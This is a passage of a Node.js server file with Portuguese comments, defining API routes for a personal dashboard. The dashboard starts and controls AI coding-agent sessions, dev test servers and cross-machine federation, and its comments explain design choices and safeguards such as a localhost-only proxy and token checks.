  if (url.pathname === '/api/dev-teste') {
    const script = path.join(os.homedir(), 'dev.sh')
    let nomes = []
    try {
      const txt = fs.readFileSync(script, 'utf8')
      nomes = [...txt.matchAll(/^\s*([\w-]+)\)\s*echo "\$HOME\/([^:"]+):(\w+):(\d+)"/gm)]
        .map((m) => ({ nome: m[1], pasta: path.join(os.homedir(), m[2]), tipo: m[3], porta: Number(m[4]), url: 'https://testedevoo.carzo.com.br/' + m[1] + '/' })) // CC-628: sem a barra final o nginx dá 404 (medido no maurice)
    } catch { /* sem o script nesta máquina: lista vazia, e a tela não oferece */ }
    /* 28/09: os criados pelo botão "criar teste de voo" moram numa lista à
       parte, que o ~/dev.sh também lê (as sessões não podem editar o script). */
    const EXTRA = path.join(os.homedir(), '.config', 'testedevoo', 'projetos.txt')
    try {
      for (const m of fs.readFileSync(EXTRA, 'utf8').matchAll(/^([\w-]+):([^:\n]+):(\w+):(\d+)\s*$/gm)) {
        if (!nomes.some((n) => n.nome === m[1])) nomes.push({ nome: m[1], pasta: path.join(os.homedir(), m[2]), tipo: m[3], porta: Number(m[4]), url: 'https://testedevoo.carzo.com.br/' + m[1] + '/' })
      }
    } catch { /* lista ainda não existe */ }
    if (req.method !== 'POST') return send(res, 200, { nomes })
    if (url.searchParams.get('acao') === 'criar') {
      /* Projeto sem teste de voo: o painel escolhe nome e porta, e abre uma
         sessão no projeto com o pedido escrito. Quem ajusta o projeto e
         registra na lista é a sessão, que enxerga o código. */
      return comCorpoAsync(req, res, 1e3, async ({ projeto, cwd }) => {
        const dir = cwdDoProjeto(cwd, projeto)
        if (!dir) return { ok: false, erro: 'projeto não encontrado nesta máquina' }
        if (nomes.some((n) => dir === n.pasta || dir.startsWith(n.pasta + path.sep) || n.pasta.startsWith(dir + path.sep))) return { ok: false, erro: 'este projeto já tem teste de voo' }
        const nome = String(projeto).replace(/^(VPS|PC)_/i, '').toLowerCase().replace(/[^a-z0-9-]+/g, '-').replace(/^-|-$/g, '').slice(0, 30) || 'projeto'
        if (nomes.some((n) => n.nome === nome)) return { ok: false, erro: 'já existe um teste de voo chamado ' + nome }
        const usadas = new Set(nomes.map((n) => n.porta))
        let porta = 5251; while (usadas.has(porta) && porta < 5299) porta += 1
        if (usadas.has(porta)) return { ok: false, erro: 'acabaram as portas do teste de voo (5250 a 5299)' }
        const rel = path.relative(os.homedir(), dir)
        const pedido = `Crie o teste de voo deste projeto, pedido do Felipe pelo painel. Ele deve abrir em https://testedevoo.carzo.com.br/${nome}/ . `
          + `1) Descubra qual app deste projeto sobe como servidor web e em qual pasta (se houver mais de um, pergunte qual). `
          + `2) Ajuste o projeto para funcionar sob o prefixo /${nome}/ usando o que o ~/dev.sh passa: Vite le VITE_BASE, Next le DEV_BASE_PATH no next.config (basePath), Expo recebe EXPO_BASE_URL, Python recebe PREFIXO e PORTA. Nao mude o comportamento de producao. `
          + `3) Acrescente UMA linha em ~/.config/testedevoo/projetos.txt no formato ${nome}:<pasta do app a partir da home, ex.: ${rel}>:<vite|next|expo|python>:${porta} (crie a pasta se faltar; nao edite o ~/dev.sh). `
          + `4) Rode ~/dev.sh ${nome} e confira que o endereco abre de verdade, sem tela branca. 5) Me diga o endereco no fim.`
        const r = await ligarRemoto(projeto, dir, { mais: true, remoto: true, perfil: 'normal', pedido })
        return r && r.ok !== false ? { ok: true, nome, porta } : r
      })
    }
    return comCorpoAsync(req, res, 1e3, async ({ nome }) => {
      const alvo = nomes.find((n) => n.nome === nome)
      if (!alvo) return { ok: false, erro: 'nome desconhecido pelo ~/dev.sh' }
      /* CC-914: a subida leva cerca de 1 minuto (gera o site e depois serve), e a tela
         desiste de esperar em 60 s. Um segundo clique nesse intervalo rodava o script
         de novo: ele mata o servidor da porta e apaga a pasta do site que a primeira
         ainda estava gerando. Medido no log de 04/10: uma subida falhou e a seguinte
         encontrou o servidor da anterior ainda de pé. Uma subida por teste de voo. */
      const emCurso = await new Promise((ok) => execFile('pgrep', ['-f', `dev\\.sh ${alvo.nome}$`], (e) => ok(!e)))
      if (emCurso) return { ok: false, erro: 'já está subindo: leva cerca de 1 minuto, espere o endereço abrir' }
      const log = fs.openSync(path.join(os.homedir(), 'logs', 'dev-teste-painel.log'), 'a')
      const filho = spawn(script, [alvo.nome], { detached: true, stdio: ['ignore', log, log], env: { ...process.env, CC_SEM_NAVEGADOR: '1' } })
      filho.unref()
      return { ok: true, url: alvo.url }
    })
  }

  if (url.pathname === '/api/subir' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, (corpo) => ({ subiu: subirServidor(corpo) }))
  }

  if (url.pathname === '/api/abrir' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ dir, como }) => ({ aberto: abrirLocal(dir, como) }))
  }

  // Botão "ligar projetos": dispara `claude --remote-control` na pasta do
  // projeto (tmux no Linux, console novo no Windows — ver remotecontrol.mjs).
  // Nunca no stream de 2s: ligar/desligar spawna processo, e "pegar link"
  // lê a tela do tmux, mais caro que o resto do stream.
  /* CC-1060, M7: "ver no PC". Abre a janela do WezTerm ligada ao servidor, onde moram as sessões
     que o painel abriu. Só por clique (POST), sem corpo: nada do que vem da tela vira comando. */
  if (url.pathname === '/api/terminal-pc/janela' && req.method === 'POST') {
    return abrirJanelaTerminal().then((r) => send(res, 200, r)).catch((e) => send(res, 400, { ok: false, error: String(e?.message || e) }))
  }
  /* GET: a tela só mostra o botão onde ele serve, isto é, neste computador, com o WezTerm instalado
     e com algum terminal aberto pelo painel. Barato: um `wezterm cli list`, só quando a tela pergunta. */
  if (url.pathname === '/api/terminal-pc/janela' && req.method === 'GET') {
    return listarTerminais().then((t) => send(res, 200, { ok: true, disponivel: Boolean(wezterm()), terminais: t.length }))
      .catch((e) => send(res, 400, { ok: false, error: String(e?.message || e) }))
  }
  /* CC-1064: rascunhos, as conversas que ainda não são projeto (src/rascunhos.mjs).
     Só sob clique e na abertura da tela Sessões; nada disso entra no stream de 2s. */
  if (url.pathname === '/api/rascunhos') {
    if (req.method === 'POST') {
      return comCorpoAsync(req, res, 1e4, async ({ acao, titulo, slug, nome }) => {
        if (acao === 'criar') return criarRascunho({ titulo })
        if (acao === 'descartar') return descartarRascunho(slug)
        if (acao === 'promover') return promoverRascunho(slug, { nome })
        throw new Error(`ação desconhecida: ${String(acao).slice(0, 40)}`)
      })
    }
    return estadoRemoto().then((vivos) => send(res, 200, {
      base: baseRascunhos(), prefixo: prefixoRascunho(), rascunhos: listarRascunhos({ vivos }), at: Date.now(),
    }))
  }
  if (url.pathname === '/api/remote-control') {
    if (req.method === 'POST') {
      return comCorpoAsync(req, res, 1e4, async ({ projeto, cwd, acao, mais, remoto, perfil, ferramenta }) => {
        /* CC-1131: `ferramenta: 'codex'` abre (ou, com `acao: 'desligar'`, fecha) uma sessão do Codex em tmux/WezTerm,
           por módulo próprio (src/codexAbrir.mjs). Sem o campo, tudo segue como o Claude sempre foi. */
        if (ferramenta === 'codex') {
          const K = await import('./codexAbrir.mjs')
          if (acao === 'desligar') return K.fecharCodex(String(projeto || ''))
          const pasta = cwdDoProjeto(cwd, projeto)
          if (!pasta) throw new Error(`projeto não encontrado: ${projeto}`)
          return K.abrirCodex(projeto, pasta, { mais: Boolean(mais) })
        }
        if (acao === 'desligar') return desligarRemoto(projeto)
        if (acao === 'link') return linkRemoto(projeto)
        /* 24/08: abrir, conectar o celular, soltar o celular e encerrar viraram
           quatro ações separadas. Antes só existiam ligar e matar, e por isso
           perder o acesso a uma conversa viva não tinha conserto pela tela —
           foi assim que uma conversa dele em pleno trabalho acabou morta.
           `conectar` e `desconectar` conversam com o menu do CLI e esperam a
           tela responder, então podem levar dezenas de segundos: quem chama
           precisa aguentar a espera, e a tela avisa que está em curso. */
        if (acao === 'conectar') return conectarRemoto(projeto)
        if (acao === 'desconectar') return desconectarRemoto(projeto)
        if (acao === 'reabrir') return reabrirRemoto(projeto, { remoto: remoto !== false })
        if (acao === 'dispensar') return dispensarRemoto(projeto)
        const dir = cwdDoProjeto(cwd, projeto)
        if (!dir) throw new Error(`projeto não encontrado: ${projeto}`)
        // `mais`: outro agente na mesma pasta, em vez de devolver o que já existe
        // `perfil`: 'ceo' abre com autoridade total (CC-359); padrão é 'normal'
        return ligarRemoto(projeto, dir, { mais: Boolean(mais), remoto: remoto !== false, perfil: perfil === 'ceo' ? 'ceo' : 'normal' })
      })
    }
    /* GET: todo projeto conhecido (pra montar a lista de botões) + o que já
       está ligado agora.

       Duas fontes, e a segunda é rede de segurança. `findProjects()` depende de
       `projectsBase()`, que sem `CC_PROJECTS_BASE` nem config depende dos jobs
       de background — e devolve ZERO em máquina que só tem sessão interativa
       (mesma raiz do CC-53). O serviço systemd desta VPS define a variável,
       então o painel de produção sempre listou certo; quem cai no buraco é o
       `cc` rodado à mão no terminal. Os `cwd` das sessões e do histórico
       cobrem isso: toda sessão que já rodou deixou um. */
    const porDir = new Map(findProjects().map((dir) => [dir, path.basename(dir)]))
    for (const j of [...readJobs(), ...readSessoes(), ...jobsHistoricos([]).mortos]) {
      const dir = String(j?.cwd || '').replace(/[\\/]+$/, '')
      if (dir && !porDir.has(dir)) porDir.set(dir, path.basename(dir))
    }
    const projetos = [...porDir].map(([dir, nome]) => ({ nome, dir }))
      .sort((a, b) => a.nome.localeCompare(b.nome))
    /* CC-129: a pasta pessoal desta máquina, para a tela poder oferecer uma
       sessão avulsa ali. Ela não é projeto e nunca aparece em `projetos`, e o
       navegador não tem como descobrir o caminho sozinho. */
    /* `volta`: quais projetos têm conversa guardada para reabrir de onde
       parou. Sem isto a tela não teria como oferecer o botão só a quem tem
       caminho de volta de verdade, e um botão que às vezes não faz nada é
       pior que botão nenhum. */
    /* CC-358: cada sessão reporta o MODO dela, lido da capa por sessão
       (`.framework/sessoes/<id>.json`). É o que faz o seletor de modo por
       sessão no cartão mostrar o estado certo de cada uma, agora que cada
       rótulo aponta para a sua conversa (CC-357). Sem conversa casada, sem
       modo: `null`, e a linha cai no modo do projeto. */
    return estadoRemoto().then((ativos) => {
      for (const info of Object.values(ativos)) {
        if (info?.conversa && info?.cwd) {
          try { info.modo = lerFramework(info.cwd, { sessao: info.conversa })?.modo || null }
          catch { info.modo = null }
        }
      }
      return send(res, 200, { projetos, ativos, casa: os.homedir(), volta: voltasRemoto() })
    })
  }

  /* CC-450: o remote-control do Antigravity, irmão do que o Claude já tem.
   *
   * ⚠️ **Achado em 07/09, depois de medir: o daemon do remote-control NÃO
   * carrega pasta nenhuma, em lugar algum.** `agy remote-control start --help`
   * só tem `--name` e `--session` — nada de projeto ou diretório. Quem carrega
   * isso é o `agy` NORMAL (`--project`, `--new-project`, `--add-dir`), que é
   * outro comando, outro processo. A pasta vazia ("CLI Project") não era bug
   * de pasta errada: era a ausência de qualquer sessão do `agy` presa a uma
   * pasta enquanto o daemon respondia. No PC e no telefone dele sempre existiu
   * uma dessas duas coisas rodando (o terminal aberto à mão), e é isso que o
   * site reconhece como "o projeto" — o daemon sozinho só diz "esta máquina
   * está de pé".
   *
   * ⚠️ **O `agy` recusa rodar sem terminal de verdade.** Testado direto:
   * `agy < /dev/null` sai na hora com "bubbletea: could not open TTY". Precisa
   * de um terminal FAKE, o mesmo truque que o botão "abrir" já usa por trás
   * (`ttyd`). Aqui não tem tela pra ele aparecer, então quem faz o papel do
   * terminal é o `script` do Linux: cria um pseudo-terminal, o `agy` acha que
   * está numa tela de verdade, e fica esperando, vivo, sem ninguém digitando.
   * Testado: o processo aguenta parado, ~270MB de memória.
   *
   * ⚠️ **Ainda é hipótese, não confirmação.** O que dá pra medir DAQUI (o
   * processo sobe, fica de pé, não estoura) foi medido. O que só aparece no
   * navegador DELE (o site reconhecer o projeto certo) continua sem prova.
   *
   * ⚠️ **Precisa das duas variáveis do barramento do usuário, à mão.** O
   * comando depende de um `systemd --user` que só existe porque
   * `loginctl enable-linger` foi ligado nesta conta (feito por ele,
   * 07/09). Sem isso, `agy remote-control status` falha com "Failed to
   * connect to bus: No medium found" — e o processo deste painel, que
   * sobe como serviço do SISTEMA (não do usuário), não herda essas
   * variáveis sozinho. Medido contra o próprio serviço rodando, não
   * suposto: `systemctl show agent-cockpit.service` não traz nenhuma das
   * duas. */
  if (url.pathname === '/api/agy-remote-control') {
    if (req.method === 'POST') {
      return comCorpoAsync(req, res, 1e3, async ({ acao, dir }) => {
        if (acao === 'desligar') {
          matarAgySessao()
          return agyRemoteControl(['remote-control', 'stop'])
        }
        /* ⚠️ **`start` em cima do que já está ligado não muda a pasta.** O
           processo já existe (systemd trata `start` de serviço ativo como
           não-operação), então trocar de projeto sem parar antes deixaria o
           Antigravity conectado na pasta ANTIGA, com a tela dizendo que
           trocou. Por isso para primeiro, sempre. */
        await agyRemoteControl(['remote-control', 'stop'])
        abrirAgySessao(dir)
        const r = await agyRemoteControl(['remote-control', 'start', '--name', 'VPS'], dir)
        /* ⚠️ **A resposta some antes da autenticação terminar, e a tela dele
           mostrava "offline" até atualizar a página.** O log do serviço
           (`journalctl --user -u antigravity-cli-daemon`) mostra a linha
           "Authenticated as ..." de 2 a 8 segundos depois de subir, em seis
           medições. Sem esperar, a aba nova abria cedo demais. 6s é o meio
           do intervalo medido, não o pior caso — se ele ainda ver "offline"
           de vez em quando, é aqui que sobe o número. */
        if (r.ok) await espera(6000)
        return r
      })
    }
    return agyRemoteControl(['remote-control', 'status']).then((r) => send(res, 200, r))
  }

  // Containers Docker desta máquina. Fora do stream, mesmo motivo da máquina
  // e dos servidores: `docker ps` spawna processo e não pode travar o tique
  // de 2s dos agentes.
  if (url.pathname === '/api/docker') {
    return listarContainers({ force: url.searchParams.has('force') }).then((d) => send(res, 200, d))
  }

  // Top processos por CPU/RAM/VRAM. É o mais caro dos três (PowerShell +
  // Get-Process de todos os processos), por isso o cache mais largo dentro
  // do próprio módulo — aqui só repassa.
  if (url.pathname === '/api/processos') {
    return estadoProcessos({ force: url.searchParams.has('force') }).then((d) => send(res, 200, d || { indisponivel: true }))
  }

  // CC-1096: navegador sem tela aberto há mais de um dia (lê /proc; null fora do Linux), e o fechar sob clique
  if (url.pathname === '/api/navegadores') {
    return import('./navegadores.mjs').then(async (N) => send(res, 200, { navegadores: await N.comAbas(N.navegadoresSemTela({ horas: Number(url.searchParams.get('horas') ?? 24) })) }))
  }
  if (url.pathname === '/api/navegadores/fechar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, async ({ pid }) => (await import('./navegadores.mjs')).fecharNavegador(pid))
  }

  // "Onde eu mexo agora": projetos ordenados por urgência. Barato de
  // propósito — só relê os mesmos jobs do snapshot, sem tempo.mjs nem spawn,
  // então pode ser consultado à vontade.
  if (url.pathname === '/api/cockpit') {
    const jobs = readJobs()
    const visitas = readConfig().visitas
    return send(res, 200, {
      projetos: porProjeto(jobs, { visitas, marcosDe: (p, o) => marcosDe(p, { ...o, jobs }) }),
      at: Date.now(),
    })
  }

  // O framework de engenharia (ver docs/produto/FRAMEWORK.md). Leitura sob
  // demanda por projeto, nunca no stream: são ~20 projetos e o tique é de 2s.
  //
  // Duas coisas que o botão NÃO faz, de propósito: não apaga a pasta
  // `.framework` (desligar preserva o MVP e o histórico de escopo; destruir
  // dado do projeto não pode ser um clique) e não registra o hook no
  // settings.json do Claude Code, que continua manual como todo hook aqui.
  // O escritório servido pelo próprio cockpit, em vez de `http://localhost:PORTA`.
  //
  // Medido em 14/08, quando o Felipe disse que o Pixel Agents não funcionava:
  // o iframe apontava para `localhost:3101`, e `localhost` é a máquina de quem
  // OLHA. No PC dele, onde o painel nasceu, isso é verdade por acaso. Abrindo
  // `cockpit.carzo.com.br` no celular, o navegador tentava a porta 3101 do
  // próprio telefone. Nunca teve chance de funcionar remotamente.
  //
  // O proxy só alcança 127.0.0.1 e só as portas declaradas em `paineis.mjs`:
  // sem essa trava, esta rota viraria um proxy aberto para a rede inteira da
  // máquina, que é o oposto de servir o painel atrás de senha.
  if (url.pathname === '/painel' || url.pathname.startsWith('/painel/')) {
    const partes = url.pathname.split('/').filter(Boolean) // ['painel', id, ...resto]
    const porta = portaRepasse(partes[1])
    if (!porta) return send(res, 404, { error: 'painel desconhecido' })

    const caminho = '/' + partes.slice(2).join('/') + (url.search || '')
    const req2 = http.request({
      host: '127.0.0.1', port: porta, path: caminho, method: req.method, headers: req.headers,
    }, (r2) => {
      res.writeHead(r2.statusCode || 502, r2.headers)
      r2.pipe(res)
    })
    req2.on('error', (e) => send(res, 502, { error: String(e.message || e) }))
    return req.pipe(req2)
  }

  // CC-47, o lado servidor da federação: recebe o estado de outra máquina.
  //
  // Autenticação é por token próprio, não pelo cookie do `cockpit-auth`: quem
  // fala aqui é outro painel, não um navegador. Token vazio significa "não
  // aceito federação", que é o padrão — sem isso, qualquer um que alcançasse a
  // porta escreveria no painel.
  if (url.pathname === '/api/federacao' && req.method === 'POST') {
    const cfg = readConfig()
    const esperado = cfg.federacao?.token || ''
    if (!esperado) return send(res, 403, { error: 'federação desligada nesta máquina' })
    if (!tokenIgual(req.headers['x-cc-token'], esperado)) return send(res, 401, { error: 'token inválido' })

    /* `comCorpoAsync` e não `comCorpo`: montar o retrato da resposta lê disco e
       devolve promessa. Sem o `await`, a resposta sairia com uma promessa
       dentro e o outro lado receberia um campo vazio sem erro nenhum. */
    return comCorpoAsync(req, res, LIMITE_PACOTE, async (bruto) => {
      const { ok, erro, pacote, pedidosParaVoce } = validarPacote(bruto)
      if (!ok) return { error: erro }
      gravarPacote(pacote)
      /* CC-1120: a mensagem que a outra máquina guardou para esta vem no corpo do envio (o PC é alcançável só neste
         sentido). Entrega pela mesma função do caminho contrário, sem segurar a resposta; o recibo vai de volta. */
      const chegados = receberPedidosParaVoce(pedidosParaVoce, origemLocal(readConfig())?.nome)
      if (chegados.novos.length) atenderPedidos(chegados.novos).catch(() => {})
      /* CC-861: as pastas da outra máquina completam o registro central DESTA (o cofre),
         sem registro paralelo: projeto em comum ganha a máquina, novo ganha entrada. */
      let registroPastas = null
      if (pacote.pastas?.length) {
        try {
          const M = await import('./migrarRegistro.mjs')
          const r = M.receberPastas({ maquina: pacote.maquina.nome, pastas: pacote.pastas })
          registroPastas = r.ok ? { novos: r.plano.novos.length, completar: r.plano.completar.length, iguais: r.plano.iguais.length, total: r.depois } : { erro: r.erro }
        } catch (e) { registroPastas = { erro: String(e?.message || e) } }
      }
      /* CC-166: a resposta do empurrão é a carona de volta.
         A VPS não alcança o PC atrás do NAT, então este é o único momento em
         que dá para entregar alguma coisa a ele: ele pergunta de 30 em 30
         segundos, e leva junto o que ficou guardado no nome dele. Nenhuma
         porta nova, nenhum serviço novo. */
      const resposta = {
        recebido: pacote.maquina,
        jobs: pacote.jobs.length,
        pedidos: pegarPedidos(pacote.maquina.nome, Date.now(), { contrato: pacote.contrato }),
        ...(chegados.ids.length ? { pedidosRecebidos: chegados.ids } : {}),
        /* CC-440, Plano de Unificação: as regras DECLARADAS para esta máquina
           vão na mesma carona dos pedidos. A diferença entre as duas coisas é a
           natureza: pedido acontece uma vez, regra vale sempre e é reafirmada a
           cada empurrão. É o que ele aprovou em 11/09, e é o que faz a máquina
           que divergiu voltar ao combinado sem ninguém clicar em nada.
           Objeto vazio quando não há declaração: campo ausente não pode ser
           lido como "desligue tudo" do outro lado. */
        regras: regrasDeclaradasPara(pacote.maquina?.nome),
        /* CC-540: o registro central vai na mesma carona. Esta máquina que
           recebeu o empurrão é o cofre (decisão de operação, não deste
           código); quem empurrou guarda a lista como espelho de leitura. */
        registro: await registroParaResposta(),
        ...(registroPastas ? { registroPastas } : {}),
        maquina: origemLocal(readConfig())?.nome || null,
        /* CC-735: ele está com o painel daqui aberto agora? O outro lado usa
           para o gancho de permissão de lá esperar a resposta dele. */
        vendo: painelAbertoAgora(),
      }

      /* Plano do cockpit 2, M5: na mesma carona vai o RETRATO desta máquina, e
         só para quem pediu pelo cabeçalho. Cliente antigo recebe exatamente o
         que recebia antes.
         Vão junto os retratos das OUTRAS máquinas guardadas aqui: é o que
         permite duas pontas se enxergarem através de quem está no meio. O do
         próprio remetente fica de fora, senão ele receberia de volta o que
         acabou de mandar e trataria como notícia de fora. */
      if (req.headers['x-cc-quer-retrato'] !== '1') return resposta
      const retratos = []
      try { retratos.push(await retratoDestaMaquina()) } catch { /* sem retrato, a resposta segue inteira */ }
      try {
        for (const p of lerPacotes()) {
          if (p?.maquina?.id && p.maquina.id !== pacote.maquina.id) retratos.push(p)
        }
      } catch { /* nenhum vizinho guardado */ }
      /* O teto do pacote vale para a resposta também: acima dele vai só o
         desta máquina, que é o que o outro lado veio buscar. */
      const tudo = { ...resposta, retratos }
      return JSON.stringify(tudo).length > LIMITE_PACOTE
        ? { ...resposta, retratos: retratos.slice(0, 1) }
        : tudo
    })
  }

  /* CC-166: enfileira "abra uma sessão no projeto X" para outra máquina.
     Só o NOME do projeto viaja: quem executa confere contra a própria lista e
     recusa o que não conhecer. Ver `pedirSessao` para o porquê. */
  /* CC-341: a mesma rota carrega a AÇÃO. Sem `acao` continua sendo "abra uma
     sessão", que é o que a tela já manda hoje. */
  if (url.pathname === '/api/federacao/pedir' && req.method === 'POST') {
    /* CC-434: `texto`, `para` e `tipo` passam a viajar, senão o recado entre
       máquinas só existe para quem chama pelo terminal — e peça alcançável
       apenas de onde ninguém está é o defeito que este painel mais repete.
       Quem valida continua sendo `pedirSessao`, uma conta só. */
    return comCorpo(req, res, 2e3, ({ maquina, projeto, acao, modo, modulo, ligar, texto, para, tipo }) =>
      pedirSessao({
        paraMaquina: maquina, projeto, acao: acao || 'sessao', modo: modo || null,
        modulo: modulo || null, ligar: typeof ligar === 'boolean' ? ligar : null,
        texto: texto || null, para: para || null, tipo: tipo || null,
        de: origemLocal().nome,
      }))
  }

  // O que chegou de fora, mais a identidade desta máquina. Serve à tela (o
  // filtro do topo) e a conferir quem está sem contato.
  /**
   * CC-446: a tela mínima da conexão, e o log que ele pediu de manhã.
   *
   * *"preciso que esse standalone me diga como tá a conexão e os arquivos que
   * tão passando pela conexão, tipo um log mesmo"*.
   *
   * Fica FORA do painel de propósito, e é o item 1c do desenho do coletor: esta
   * página tem que responder quando a outra ponta está fora do ar, que é
   * justamente quando o painel completo não abre. Por isso ela não calcula
   * nada, não desenha gráfico e não cruza máquina: lê o diário em disco e
   * mostra.
   */
  if (url.pathname === '/api/conexao') {
    return Promise.all([
      import('./diarioEnvios.mjs'),
      import('./travasDaMaquina.mjs').catch(() => null),
    ]).then(([D, T]) => {
      const cfg = readConfig()
      let travas = null
      try { travas = T ? T.travasDaqui() : null } catch { travas = null }
      return send(res, 200, {
        ...D.situacao(),
        maquina: cfg.maquina || null,
        reportaPara: cfg.federacao?.enviarPara || null,
        travas,
      })
    }).catch((e) => send(res, 500, { error: String(e?.message || e) }))
  }

  if (url.pathname === '/conexao' || url.pathname === '/conexao/') {
    try {
      const html = fs.readFileSync(path.join(HERE, 'conexao.html'), 'utf8')
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
      return res.end(html)
    } catch (e) {
      return send(res, 500, { error: `não achei a página da conexão: ${e?.message}` })
    }
  }

  if (url.pathname === '/api/federacao') {
    const cfg = readConfig()
    const pacotes = lerPacotes()
    return send(res, 200, {
      maquina: origemLocal(cfg),
      maquinas: maquinasConhecidas(pacotes, origemLocal(cfg), retratoComCache(todosOsJobs())),
      // O token VAI para a tela, e é decisão consciente: ele precisa ser
      // copiado para a outra máquina, e quem chega aqui já passou pela senha do
      // `cockpit-auth`. O painel também só escuta em 127.0.0.1. A tela o
      // esconde atrás de um clique, para não vazar em print.
      // CC-722: só para a PRÓPRIA página aberta num navegador. Um GET forjado
      // do lado do servidor (site de cliente com falha, nesta mesma VPS) chega
      // sem esse cabeçalho e não leva o token.
      token: String(req.headers['sec-fetch-site'] || '') === 'same-origin' ? (cfg.federacao?.token || '') : '',
      configurada: Boolean(cfg.federacao?.token),
      enviandoPara: cfg.federacao?.enviarPara || '',
      // CC-340: pausar não apaga token nem endereço, só para de mandar.
      ativo: cfg.federacao?.ativo !== false,
      /* CC-165: as duas perguntas dele sobre confiabilidade, respondidas com
         dado e não com promessa. `empurrando` é o resultado do último envio
         de verdade (null antes do primeiro); `autostart` diz se este painel
         volta sozinho quando a máquina reinicia, que é o que separa "está no
         ar agora" de "fica no ar". */
      empurrando: ultimoEmpurrao,
      autostart: fs.existsSync(caminhoAutostart()),
      pacotes: pacotes.map((p) => ({
        maquina: p.maquina, jobs: p.jobs.length, em: p.em, idadeMs: p.idadeMs, semContato: p.semContato,
        /* CC-165: o backlog que a outra máquina reportou. Vai aqui e não numa
           rota nova porque quem pergunta "o que a outra máquina tem para
           fazer?" já está olhando esta tela. */
        backlogs: p.backlogs || [],
      })),
    })
  }

  // Configuração da federação: nome desta máquina, token e para onde empurrar.
  if (url.pathname === '/api/federacao/config' && req.method === 'POST') {
    return comCorpo(req, res, 2e3, ({ nome, token, enviarPara }) => {
      if (typeof nome === 'string' && nome.trim()) setMaquina({ nome: nome.trim() })
      if (typeof token === 'string' || typeof enviarPara === 'string') setFederacao({ token, enviarPara })
      const cfg = readConfig()
      return {
        maquina: origemLocal(cfg),
        configurada: Boolean(cfg.federacao?.token),
        enviandoPara: cfg.federacao?.enviarPara || '',
      }
    })
  }

  // Empurra agora, sob clique: serve para o Felipe testar sem esperar o ciclo.
  if (url.pathname === '/api/federacao/enviar' && req.method === 'POST') {
    return empurrar().then((r) => send(res, 200, r)).catch((e) => send(res, 200, { ok: false, erro: String(e) }))
  }

  // CC-340: pausar/retomar, sem mexer em token nem endereço. A bandeja chama
  // estas duas, pelo mesmo `cc federar pausar`/`retomar` que o terminal usa.
  if (url.pathname === '/api/federacao/pausar' && req.method === 'POST') {
    setFederacao({ ativo: false })
    return send(res, 200, { ok: true, ativo: false })
  }
  if (url.pathname === '/api/federacao/retomar' && req.method === 'POST') {
    setFederacao({ ativo: true })
    return send(res, 200, { ok: true, ativo: true })
  }

  // O glossário: os documentos reduzidos ao que cabe numa tela.
  //
  // Pedido do Felipe em 14/08: "se eu quiser lembrar o que que é a bancada que
  // eu mesmo criei há pouco tempo atrás, eu já não lembro, eu teria que
  // pesquisar pra ler. E eu não posso, toda hora que eu esquecer, ficar lendo
  // um documento gigante." Ler ~36 arquivos é I/O demais pro tique de 2s, então
  // fica aqui, sob demanda, como o roadmap e os processos.
  if (url.pathname === '/api/glossario') {
    // Sem projeto informado, o glossário é o DESTE repositório, e o caminho sai
    // do próprio módulo. `process.cwd()` não serve: o serviço systemd roda com
    // WorkingDirectory no home, e ali não existe `docs/` — a rota devolvia zero
    // verbete no painel de produção enquanto funcionava no teste local.
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
      || path.resolve(HERE, '..')
    const verbetes = buscar(lerGlossario(dir), url.searchParams.get('q'))
    /* CC-229: as explicações longas viajam junto, na mesma rota. Rota nova
       significaria dois pedidos para a mesma pergunta ("o que é isto?"), e o
       arquivo é pequeno o bastante para não pesar. */
    return send(res, 200, {
      verbetes, termos: termosDe(verbetes), palavras: lerPalavrasDaTela(dir), at: Date.now(),
    })
  }

  // O que depende do FELIPE, de todos os projetos, num lugar só.
  //
  // Pedido dele no mesmo dia: as tarefas que a IA não pode fazer (cortar um
  // asset, logar uma conta, autorizar sudo, decidir) não tinham onde morar. O
  // painel só mostrava to-do de agente, que é trabalho meu, não dele.
  //
  // Sai do snapshot que já está em memória: zero I/O novo, e por isso pode ser
  // chamado à vontade.
  /* CC-858 (#pedidos): o pedido que ele digita para os agentes e a lista dos
     pedidos com o estado. A limpeza das tarefas paradas é a gaveta da Início. */
  // CC-850: o pedido aberto, com as micro tarefas, a prova do robô e o diário
  if (url.pathname === '/api/pedidos/detalhe') {
    const projetos = findProjects().map((raiz) => ({ raiz }))
    try { return send(res, 200, { ok: true, ...detalharPedido({ raiz: url.searchParams.get('raiz'), id: url.searchParams.get('id') }, projetos) }) } catch (e) { return send(res, 200, { ok: false, erro: e.message }) }
  }
  if (url.pathname === '/api/pedidos') {
    const projetos = findProjects().map((raiz) => ({ raiz }))
    if (req.method === 'POST') {
      return comCorpo(req, res, 8e3, ({ texto, raiz }) => {
        try { const i = criarPedido({ texto, raiz }, projetos); return { ok: true, id: i.id, projeto: raiz } } catch (e) { return { ok: false, erro: e.message } }
      })
    }
    const texto = url.searchParams.get('texto') || ''
    const { palpite, alternativas } = adivinharProjeto(texto, projetos)
    return send(res, 200, {
      palpite, alternativas: alternativas.map(({ raiz, nome }) => ({ raiz, nome })),
      // com texto é só o palpite, que sai a cada pausa na digitação: ler todos os backlogs custa ~230 ms
      ...(texto ? {} : { pedidos: listarPedidos(projetos) }), at: Date.now(),
    })
  }
  if (url.pathname === '/api/meu') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 4e3, ({ acao, id: alvo, texto, projeto, frente, porque, feito }) => {
        if (acao === 'marcar') return marcarMeu(alvo, feito)
        if (acao === 'remover') return removerMeu(alvo)
        if (acao === 'descartar') return descartarMeu(alvo)
        return acrescentarMeu({ texto, projeto, frente, porque })
      })
    }
    // CC-227: a pendência sai daqui já dizendo de qual máquina ela é
    const tarefas = tudoMeu(snapshot().jobs, { maquinaLocal: origemLocal(readConfig())?.nome || null })
    return send(res, 200, { tarefas, abertas: tarefas.filter((t) => !t.feito).length, at: Date.now() })
  }

  /* CC-118: as mensagens que ele digitou e a fila descartou. Rota SEPARADA e só
     sob clique: ler o registro inteiro custa meio segundo em 43 MB, e no stream
     de 2 segundos isso travaria o painel (a armadilha do transcrito, de novo). */
  if (url.pathname === '/api/fila-perdida') {
    /* TODAS as sessões, não a mais recente. Ele pegou o defeito na primeira
       versão: "só tá aparecendo uma, não eram 74?" — a rota escolhia a sessão de
